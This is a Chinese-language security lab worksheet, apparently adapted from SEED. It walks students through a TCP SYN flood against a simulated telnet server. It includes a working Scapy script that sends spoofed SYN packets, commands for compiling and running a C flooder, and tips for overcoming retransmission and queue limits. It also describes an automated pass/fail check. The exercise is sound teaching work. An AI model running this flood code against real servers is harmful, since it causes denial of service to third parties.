在 SYN 洪泛中，攻击者向服务器的 TCP 端口发送大量 SYN 数据包，却从不完成三次握手：要么伪造源地址，要么不回应。每个 SYN 都会占用服务器半开连接队列中的一个位置：收到了 SYN，发出了 SYN-ACK，还没有 ACK。队列满了，服务器就无法接受新的连接。（[SYN 洪泛与 SYN Cookie](#concepts-syn-flooding-and-syn-cookies)）

队列大小是一项系统设置。记下它的值。在 `victim` 标签页里运行：

```
root@victim:~# sysctl net.ipv4.tcp_max_syn_backlog
```

`netstat -nat` 能显示队列用了多少。半开连接处于 `SYN_RECV` 状态，已完成的连接处于 `ESTABLISHED` 状态。

### 任务 1.1：用 Python 发起攻击

1. 这个程序发送伪造的 SYN 数据包，源地址、端口和序列号都是随机的。填上缺失的值（`*`），让它对准受害者的 telnet 服务器，再保存为 `~/lab/synflood.py`：

   ```python
   #!/usr/bin/env python3
   from scapy.all import IP, TCP, send
   from ipaddress import IPv4Address
   from random import getrandbits

   ip = IP(dst="*.*.*.*")
   tcp = TCP(dport=**, flags='S')
   pkt = ip/tcp

   while True:
       pkt[IP].src    = str(IPv4Address(getrandbits(32)))  # source IP
       pkt[TCP].sport = getrandbits(16)    # source port
       pkt[TCP].seq   = getrandbits(32)    # sequence number
       send(pkt, verbose = 0)
   ```

2. 清空受害者的 TCP 缓存。SYN Cookie 关闭时，内核会把队列的四分之一留给“已验证的目标”：攻击前连接过受害者的主机，在攻击期间仍然能连上。在 `victim` 标签页里，先显示受害者对这些主机的记录，再清空它：

   ```
   root@victim:~# ip tcp_metrics show
   root@victim:~# ip tcp_metrics flush
   ```

3. 在 `seed@VM` 标签页里以 root 身份运行你的程序：`sudo python3 ~/lab/synflood.py`。
4. 让它至少运行一分钟。然后在 `user1` 标签页里，试着 telnet 到受害者：`telnet 10.9.0.5`。

你的攻击一开始很可能会失败。除了 TCP 缓存，常见的原因和对应的办法如下：

- **重传**。受害者会把每个 SYN-ACK 重发几次（`sysctl net.ipv4.tcp_synack_retries`，默认是 5），然后释放这个位置。你的程序和真正的 telnet SYN 会争抢每个空出来的位置，而 Python 可能太慢，抢不过。把你的程序一次运行好几份。

- **队列大小**。队列越小越容易填满。在受害者上试试 `sysctl -w net.ipv4.tcp_max_syn_backlog=80`；其中四分之一是预留的，所以剩下大约 60 个位置。攻击进行时，数一数半开连接：

  ```
  root@victim:~# netstat -tna | grep SYN_RECV | wc -l
  root@victim:~# ss -n state syn-recv sport = :23 | wc -l
  ```

  在这个内核上，`ss` 会先打印一行无害的 `RTNETLINK answers: Invalid argument`，再给出计数；`netstat` 不会。

> **Note:** 这台机器是模拟出来的，所以 Python 在这里发包比在 SEED 的虚拟机上慢。你可能需要同时运行更多份程序。

> **Questions:** 要达到不错的成功率，你需要同时运行几份程序？攻击进行时，你数到多少个半开连接？这个数和队列大小相比如何？

### 任务 1.2：用 C 发起攻击

如果你发送伪造 SYN 数据包的速度够快，除了 TCP 缓存，上面的问题都会消失。`~/lab/volumes/synflood.c` 是 SEED 的 C 语言版本。

1. 把队列大小恢复成最初的值（你一开始记下的那个），再清空一次 TCP 缓存。
2. 在 `seed@VM` 标签页里编译这个程序，用它攻击受害者：

   ```
   $ cd ~/lab/volumes
   $ gcc -o synflood synflood.c
   $ sudo ./synflood 10.9.0.5 23
   ```

3. 再从 `user1` 试着 telnet 到受害者。

> **Questions:** 结果和 Python 版本的相比如何？差别是什么造成的？

> **Differs from SEED:** 这里省略了 SEED 的任务 1.3（SYN Cookie），因为这个内核编译时没有启用它。

> **Check:** 检查会统计受害者 telnet 端口上的半开连接。只要至少有 20 个，检查就通过，所以要在攻击进行时点它。
